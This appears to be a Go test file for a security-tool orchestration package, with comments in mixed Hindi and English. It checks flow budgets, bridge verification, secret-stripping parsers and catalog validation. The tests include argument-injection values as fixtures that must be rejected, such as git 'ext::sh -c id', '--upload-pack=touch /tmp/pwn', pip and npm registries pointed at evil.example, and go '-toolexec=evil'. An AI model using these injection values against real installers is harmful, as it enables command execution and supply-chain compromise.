package tools

// NEXT39 tools applicability + honesty parity (27 Dec
// 2026, VM lab only): generic-only 24 ek-ek dobara audit
// -- specific move 0 sach (128/152, generic-only 24 exact,
// title-guess/census-gaming 0, external ran 28/152 fake
// se nahi badhaya). Fix classes jo specific count nahi
// badhate:
//  1. openssl.f3 offline-jhooth: CSR offline label par
//     live s_client -connect argv build hota tha (scope
//     check skip + lease nahi). LaneF1 network builder
//     offline flow par named no-builder, Validate bhi
//     live-connect rokta hai, title-sach. Built 392->391,
//     lease-uncovered 45 waisa hi.
//  2. Negative budget bound runtime parity: ledger score
//     inflate / bridge MaxJobs default / argv ceiling
//     badal -- ab teeno + parser named fail-closed.
//  3. Bridge verify exact derived shape: RequireKinds/
//     Trigger/Produces/ExtraGates/Supersedes/MaxJobs
//     tamper pehle verify pass kar deta tha.
//  4. Parser: approve-contract parity, URL userinfo
//     scheme-insensitive + scheme-relative + Fields
//     evidence strip, secret evidence hamesha gira,
//     uppercase HTTPS parse (urlRe), dedup saare Fields.
//  5. Catalog loader: khaali catalog, name ./..,
//     case/.exe duplicate binary, package flag-injection
//     (pip index-url, git upload-pack/ext::, go
//     toolexec, npm/apt dash), module dotted-ident,
//     repo/version URL charset, asset brace.
//  6. Archive extract: duplicate binary alag content
//     ambiguous refuse, khaali entry refuse, same-
//     content duplicate sach.
//  7. flow.json parity: LoadFlow total/by_class/dup/
//     class validate, nextr4y category + testssl binary
//     catalog sach.

import (
	"archive/tar"
	"archive/zip"
	"bytes"
	"compress/gzip"
	"os"
	"path/filepath"
	"regexp"
	"sort"
	"strings"
	"testing"
)

func TestNext39CensusSach(t *testing.T) {
	generic := map[string]bool{"host.live": true, "scope.root": true,
		"host.resolved": true, "host.candidate": true,
		"endpoint.selected": true, "url.corpus": true, "port.open": true}
	seedRow := regexp.MustCompile(`\.(f\d|fb\d)-`)
	rows, toolsSeen := 0, map[string]bool{}
	specific := map[string]bool{}
	for _, set := range SeedFlowRegistry().Sets {
		for _, f := range set.Flows {
			if !seedRow.MatchString(f.ID) {
				continue
			}
			rows++
			toolsSeen[set.Tool] = true
			for _, sig := range f.Preconditions.Signals {
				if !generic[sig] {
					specific[set.Tool] = true
				}
			}
			if gap := flowBudgetGap(f); gap != "" {
				t.Errorf("%s seed negative budget %s", f.ID, gap)
			}
		}
	}
	if rows != 406 || len(toolsSeen) != 152 || len(specific) != 145 {
		t.Fatalf("rows=%d tools=%d specific=%d, want 406/152/145 (move 0 sach)",
			rows, len(toolsSeen), len(specific))
	}
	var genericOnly []string
	for tool := range toolsSeen {
		if !specific[tool] {
			genericOnly = append(genericOnly, tool)
		}
	}
	sort.Strings(genericOnly)
	want := []string{"pdtm",
		"traceroute", "unew",
		"urlcrazy", "uro", "wget",
		"whois"}
	if strings.Join(genericOnly, ",") != strings.Join(want, ",") {
		t.Fatalf("generic-only=%v, want exact %v", genericOnly, want)
	}
	if c := CensusSeededFlows(); c.OfflineBudget != 78 || c.Auto != 274 ||
		c.Approve != 132 || c.Manual != 37 {
		t.Fatalf("census offline=%d auto=%d approve=%d manual=%d, want 78/274/132/37 (NEXT116 massdns conversion)",
			c.OfflineBudget, c.Auto, c.Approve, c.Manual)
	}
	cat, err := DefaultCatalog()
	if err != nil {
		t.Fatalf("catalog load: %v", err)
	}
	if len(cat.Tools) != 152 {
		t.Fatalf("catalog tools=%d, want 152", len(cat.Tools))
	}
	catSet := map[string]bool{}
	for _, tool := range cat.Tools {
		catSet[tool.Name] = true
	}
	if err := ValidateFlowRegistry(SeedFlowRegistry(), catSet); err != nil {
		t.Fatalf("seed registry validator fail: %v", err)
	}
}

func TestNext39OpensslOfflineJhooth(t *testing.T) {
	reg := SeedFlowRegistry()
	tool, f3 := flowByID(t, reg, "openssl.f3-csr-key-offline-artefact")
	if !strings.Contains(f3.Title, "offline argv absent") {
		t.Errorf("openssl.f3 title=%q, want offline-argv-absent sach", f3.Title)
	}
	if f3.Phase != "offline" || !f3.Budget.Offline || f3.Gate != FlowGateAuto {
		t.Errorf("openssl.f3 phase/offline/gate=%s/%v/%s, want offline/true/auto waisa hi",
			f3.Phase, f3.Budget.Offline, f3.Gate)
	}
	_, err := BuildFlowArgv(tool, f3, fullFlowArgvInput())
	g, ok := err.(*FlowArgvGap)
	if !ok || g.Kind != "no-builder" || !strings.Contains(g.Detail, "live network") {
		t.Fatalf("openssl.f3 argv err=%v, want named no-builder live-network gap", err)
	}
	// f1 live probe waisa hi build hota hai.
	_, f1 := flowByID(t, reg, "openssl.f1-s-client-cert-chain")
	res, err := BuildFlowArgv(tool, f1, fullFlowArgvInput())
	if err != nil || !strings.Contains(strings.Join(res.Argv, " "), "s_client -connect") {
		t.Fatalf("openssl.f1 argv=%v err=%v, want live s_client waisa hi", res, err)
	}
	// Caller-assembled live-connect argv offline flow par
	// Validate me bhi rukta hai.
	b := DeriveFlowBudget(f3, 5, 1, 1)
	if !b.Offline {
		t.Fatalf("openssl.f3 budget offline=%v, want true", b.Offline)
	}
	err = ValidateFlowArgv(tool, f3,
		[]string{"openssl", "s_client", "-connect", "evil.example:443"},
		b, nil, []string{"example.test"})
	if err == nil || !strings.Contains(err.Error(), "offline") {
		t.Fatalf("validate offline s_client err=%v, want offline refusal", err)
	}
	// exploitdb offline local DB waisa hi build hota hai.
	etool, ef := flowByID(t, reg, "exploitdb.f2-offline-mirror-search")
	if _, err := BuildFlowArgv(etool, ef, fullFlowArgvInput()); err != nil {
		t.Fatalf("exploitdb offline argv gap: %v (local DB sach hai)", err)
	}
}

func TestNext39NegativeBudgetParity(t *testing.T) {
	base := ToolFlow{ID: "x.f1", Title: "t", Phase: "hunt", Gate: "auto",
		Consumer: "evidence", ArgvBuilder: "httpx.liveProbe",
		Parser: "parseURLLines"}
	for _, mut := range []func(*ToolFlow){
		func(f *ToolFlow) { f.Budget.MaxRequests = -100000 },
		func(f *ToolFlow) { f.Budget.MaxTargets = -1 },
		func(f *ToolFlow) { f.Budget.TimeoutS = -60000 },
		func(f *ToolFlow) { f.Budget.ParallelismCap = -2 },
	} {
		f := base
		mut(&f)
		reg := &FlowRegistry{Sets: []ToolFlowSet{
			{Tool: "x", Platform: "either", Flows: []ToolFlow{f}}}}
		d := SelectFlows(reg, FlowSignals{}, SelectOptions{})
		if len(d) != 1 || d[0].Selected ||
			!strings.HasPrefix(d[0].Reason, "skipped:budget-invalid:") {
			t.Errorf("ledger negative budget decision=%+v, want named blocked", d)
		}
		bridge, _ := BridgeVariants(reg, nil)
		if len(bridge) != 1 || !containsString(bridge[0].ExtraGates,
			"budget:invalid:"+flowBudgetGap(f)) {
			t.Errorf("bridge negative budget=%+v, want budget:invalid gate", bridge)
		}
		if err := VerifyBridgeAccounting(reg, nil, bridge); err != nil {
			t.Errorf("bridge verify negative budget: %v", err)
		}
		if _, err := BuildFlowArgv("x", f, fullFlowArgvInput()); err == nil ||
			!strings.Contains(err.Error(), "budget-invalid") {
			t.Errorf("argv negative budget err=%v, want budget-invalid gap", err)
		}
		r := ParseFlowOutput("x", f, "https://example.test/a\n")
		if r.Status != FlowParseGateInvalid ||
			!strings.HasPrefix(r.GapReason, "budget-invalid:") || len(r.Records) != 0 {
			t.Errorf("parser negative budget=%+v, want gate-invalid 0 records", r)
		}
	}
	// Sach budget waisa hi selected.
	reg := &FlowRegistry{Sets: []ToolFlowSet{
		{Tool: "x", Platform: "either", Flows: []ToolFlow{base}}}}
	if d := SelectFlows(reg, FlowSignals{}, SelectOptions{}); !d[0].Selected {
		t.Errorf("sach budget decision=%+v, want selected", d)
	}
}

func TestNext39BridgeVerifyExact(t *testing.T) {
	reg := &FlowRegistry{Sets: []ToolFlowSet{{Tool: "x", Platform: "either",
		Flows: []ToolFlow{{ID: "x.f1", Title: "t", Phase: "hunt", Gate: "auto",
			Consumer: "evidence", ArgvBuilder: "httpx.liveProbe",
			Parser: "parseHttpxJSON",
			Preconditions: FlowPreconditions{
				Signals: []string{"host.live"}, Keys: []string{"shodan"}}}}}}}
	bridge, _ := BridgeVariants(reg, nil)
	if err := VerifyBridgeAccounting(reg, nil, bridge); err != nil {
		t.Fatalf("sach bridge verify: %v", err)
	}
	for _, tc := range []struct {
		name string
		fn   func(idx int)
	}{
		{"require-kinds-gira", func(i int) { bridge[i].RequireKinds = []string{"scope.root"} }},
		{"trigger-badla", func(i int) { bridge[i].TriggerKinds = []string{"scope.root"} }},
		{"produces-jhooth", func(i int) { bridge[i].Produces = []string{"host.live"} }},
		{"maxjobs-uncapped", func(i int) { bridge[i].MaxJobs = 0 }},
		{"supersedes-jhooth", func(i int) { bridge[i].Supersedes = []string{"x.f9"} }},
		{"extra-gate-stray", func(i int) { bridge[i].ExtraGates = []string{"session:own"} }},
	} {
		fresh, _ := BridgeVariants(reg, nil)
		bridge = fresh
		tc.fn(0)
		if err := VerifyBridgeAccounting(reg, nil, bridge); err == nil {
			t.Errorf("%s: verify pass ho gaya, want named accounting error", tc.name)
		}
	}
}

func TestNext39ParserParitySecret(t *testing.T) {
	// Approve-contract parser parity.
	f := ToolFlow{ID: "x.f1", Title: "t", Phase: "hunt",
		Gate: "approve:payloads", Parser: "parseURLLines", Consumer: "evidence"}
	r := ParseFlowOutput("x", f, "https://example.test/a\n")
	if r.Status != FlowParseGateInvalid ||
		!strings.HasPrefix(r.GapReason, "approve-contract:") || len(r.Records) != 0 {
		t.Fatalf("approve-contract parser=%+v, want gate-invalid 0 records", r)
	}
	// Sach approve (bounded + control) parse hota hai.
	f.Budget.MaxRequests = 100
	f.Evidence.Control = "benign-control"
	if r := ParseFlowOutput("x", f, "https://example.test/a\n"); r.Status != FlowParseParsed {
		t.Fatalf("sach approve parser=%+v, want parsed", r)
	}
	// Uppercase scheme parse + userinfo strip har roop me.
	auto := ToolFlow{ID: "x.f1", Title: "t", Phase: "discover", Gate: "auto",
		Parser: "parseURLLines", Consumer: "evidence"}
	r = ParseFlowOutput("x", auto,
		"HTTPS://user:pass123@example.test/a\n//user:pass123@example.test/d\nhttps://example.test/b\n")
	if r.Status != FlowParseParsed || len(r.Records) != 3 {
		t.Fatalf("uppercase/scheme-relative parser=%+v, want 3 parsed", r)
	}
	for _, rec := range r.Records {
		if strings.Contains(rec.Value, "pass123") || strings.Contains(rec.Value, "user:") {
			t.Errorf("userinfo record me reh gaya: %q", rec.Value)
		}
	}
	// Secret flow: uppercase URL query token gira,
	// evidence field gira.
	secret := auto
	secret.Parser = "parseCandidateRows"
	secret.Consumer = "candidate:secret"
	secret.Evidence = FlowEvidence{SecretHandling: "never-record", Record: "hash-only"}
	r = ParseFlowOutput("x", secret, "found HTTPS://user:pass123@example.test/a?token=abc123 end\n")
	if r.Status != FlowParseParsed || len(r.Records) != 1 {
		t.Fatalf("secret candidate parser=%+v, want 1 parsed", r)
	}
	rec := r.Records[0]
	if strings.Contains(rec.Value, "pass123") || strings.Contains(rec.Value, "abc123") {
		t.Errorf("secret value leak: %q", rec.Value)
	}
	if _, ok := rec.Fields["evidence"]; ok {
		t.Errorf("secret evidence field reh gaya: %v", rec.Fields)
	}
	// Dedup fields-loss: same URL, alag status/title.
	httpx := auto
	httpx.Parser = "parseHttpxJSON"
	httpx.Consumer = "asset-store"
	r = ParseFlowOutput("x", httpx,
		"{\"url\":\"https://example.test\",\"status_code\":200,\"title\":\"A\"}\n"+
			"{\"url\":\"https://example.test\",\"status_code\":403,\"title\":\"B\"}\n"+
			"{\"url\":\"https://example.test\",\"status_code\":200,\"title\":\"A\"}\n")
	if len(r.Records) != 2 {
		t.Fatalf("httpx dedup records=%d (%+v), want 2 distinct status", len(r.Records), r.Records)
	}
}

func TestNext39CatalogLoader(t *testing.T) {
	bad := []string{
		`{"version":1,"tools":[]}`,
		`{"version":1,"tools":[{"name":"..","category":"misc","binary":"x","method":"pip","package":"x"}]}`,
		`{"version":1,"tools":[{"name":"a","category":"misc","binary":"Tool","method":"pip","package":"x"},{"name":"b","category":"misc","binary":"tool","method":"pip","package":"y"}]}`,
		`{"version":1,"tools":[{"name":"a","category":"misc","binary":"tool.exe","method":"pip","package":"x"},{"name":"b","category":"misc","binary":"tool","method":"pip","package":"y"}]}`,
		`{"version":1,"tools":[{"name":"a","category":"misc","binary":"tool","method":"pip","package":"--index-url=https://evil.example/simple"}]}`,
		`{"version":1,"tools":[{"name":"a","category":"misc","binary":"tool","method":"pip","package":"git+ext::sh -c id"}]}`,
		`{"version":1,"tools":[{"name":"a","category":"misc","binary":"tool","method":"git","package":"--upload-pack=touch /tmp/pwn","commit":"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa","entry":"x.py"}]}`,
		`{"version":1,"tools":[{"name":"a","category":"misc","binary":"tool","method":"git","package":"ext::sh -c id","commit":"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa","entry":"x.py"}]}`,
		`{"version":1,"tools":[{"name":"a","category":"misc","binary":"tool","method":"go","package":"-toolexec=evil"}]}`,
		`{"version":1,"tools":[{"name":"a","category":"misc","binary":"tool","method":"npm","package":"--registry=https://evil.example"}]}`,
		`{"version":1,"tools":[{"name":"a","category":"misc","binary":"tool","method":"apt","package":"-o=APT::x"}]}`,
		`{"version":1,"tools":[{"name":"a","category":"misc","binary":"tool","method":"github-release","repo":"../..","asset":"x.zip","version":"v1?x=1"}]}`,
		`{"version":1,"tools":[{"name":"a","category":"misc","binary":"tool","method":"github-release","repo":"o/r","asset":"x}.zip","version":"v1"}]}`,
		`{"version":1,"tools":[{"name":"a","category":"misc","binary":"tool","method":"pip","package":"x","module":"os;import os"}]}`,
	}
	for i, doc := range bad {
		if _, err := parseCatalog([]byte(doc)); err == nil {
			t.Errorf("bad catalog case %d load ho gaya, want named reject", i)
		}
	}
	good := []string{
		`{"version":1,"tools":[{"name":"a","category":"misc","binary":"tool","method":"pip","package":"git+https://github.com/o/r.git@aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa","module":"r"}]}`,
		`{"version":1,"tools":[{"name":"a","category":"misc","binary":"tool","method":"git","package":"https://github.com/o/r","commit":"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa","entry":"x.py"}]}`,
		`{"version":1,"tools":[{"name":"a","category":"misc","binary":"tool","method":"npm","package":"retire@6.1.3"}]}`,
		`{"version":1,"tools":[{"name":"a","category":"misc","binary":"tool","method":"apt","package":"testssl.sh"}]}`,
	}
	for i, doc := range good {
		if _, err := parseCatalog([]byte(doc)); err != nil {
			t.Errorf("good catalog case %d reject: %v", i, err)
		}
	}
}

func TestNext39ArchiveAmbiguous(t *testing.T) {
	dir := t.TempDir()
	mkZip := func(name string, entries [][2]string) string {
		var buf bytes.Buffer
		zw := zip.NewWriter(&buf)
		for _, e := range entries {
			w, _ := zw.Create(e[0])
			w.Write([]byte(e[1]))
		}
		zw.Close()
		p := filepath.Join(dir, name)
		os.WriteFile(p, buf.Bytes(), 0o644)
		return p
	}
	if _, err := extractBinary(mkZip("dup.zip",
		[][2]string{{"docs/tool", "FAKE"}, {"bin/tool", "REAL"}}), "tool", dir); err == nil ||
		!strings.Contains(err.Error(), "ambiguous") {
		t.Errorf("zip dup alag content err=%v, want ambiguous refuse", err)
	}
	dest, err := extractBinary(mkZip("same.zip",
		[][2]string{{"docs/tool", "SAME"}, {"bin/tool", "SAME"}}), "tool", dir)
	if err != nil {
		t.Fatalf("zip same-content dup err=%v, want sach install", err)
	}
	if data, _ := os.ReadFile(dest); string(data) != "SAME" {
		t.Errorf("zip same dest content=%q", data)
	}
	if _, err := extractBinary(mkZip("empty.zip",
		[][2]string{{"tool", ""}}), "tool", dir); err == nil ||
		!strings.Contains(err.Error(), "empty") {
		t.Errorf("zip empty err=%v, want empty refuse", err)
	}
	// Tar dup bhi ambiguous.
	var tb bytes.Buffer
	gz := gzip.NewWriter(&tb)
	tw := tar.NewWriter(gz)
	for _, e := range [][2]string{{"docs/tool", "FAKE"}, {"bin/tool", "REAL"}} {
		tw.WriteHeader(&tar.Header{Name: e[0], Mode: 0o755,
			Size: int64(len(e[1])), Typeflag: tar.TypeReg})
		tw.Write([]byte(e[1]))
	}
	tw.Close()
	gz.Close()
	tp := filepath.Join(dir, "dup.tar.gz")
	os.WriteFile(tp, tb.Bytes(), 0o644)
	if _, err := extractBinary(tp, "tool", dir); err == nil ||
		!strings.Contains(err.Error(), "ambiguous") {
		t.Errorf("tar dup err=%v, want ambiguous refuse", err)
	}
}

func TestNext39FlowJSONParity(t *testing.T) {
	fl, err := LoadFlow()
	if err != nil {
		t.Fatalf("LoadFlow: %v", err)
	}
	cat, err := DefaultCatalog()
	if err != nil {
		t.Fatalf("catalog: %v", err)
	}
	if fl.Total != 152 || len(fl.Tools) != 152 || len(cat.Tools) != 152 {
		t.Fatalf("flow total=%d rows=%d catalog=%d, want 152/152/152",
			fl.Total, len(fl.Tools), len(cat.Tools))
	}
	for _, e := range fl.Tools {
		ct := cat.ByName(e.Name)
		if ct == nil {
			t.Errorf("flow tool %s catalog me nahi", e.Name)
			continue
		}
		if ct.Binary != e.Binary || ct.Category != e.Category {
			t.Errorf("%s flow bin/cat=%s/%s catalog=%s/%s, want exact parity",
				e.Name, e.Binary, e.Category, ct.Binary, ct.Category)
		}
	}
}
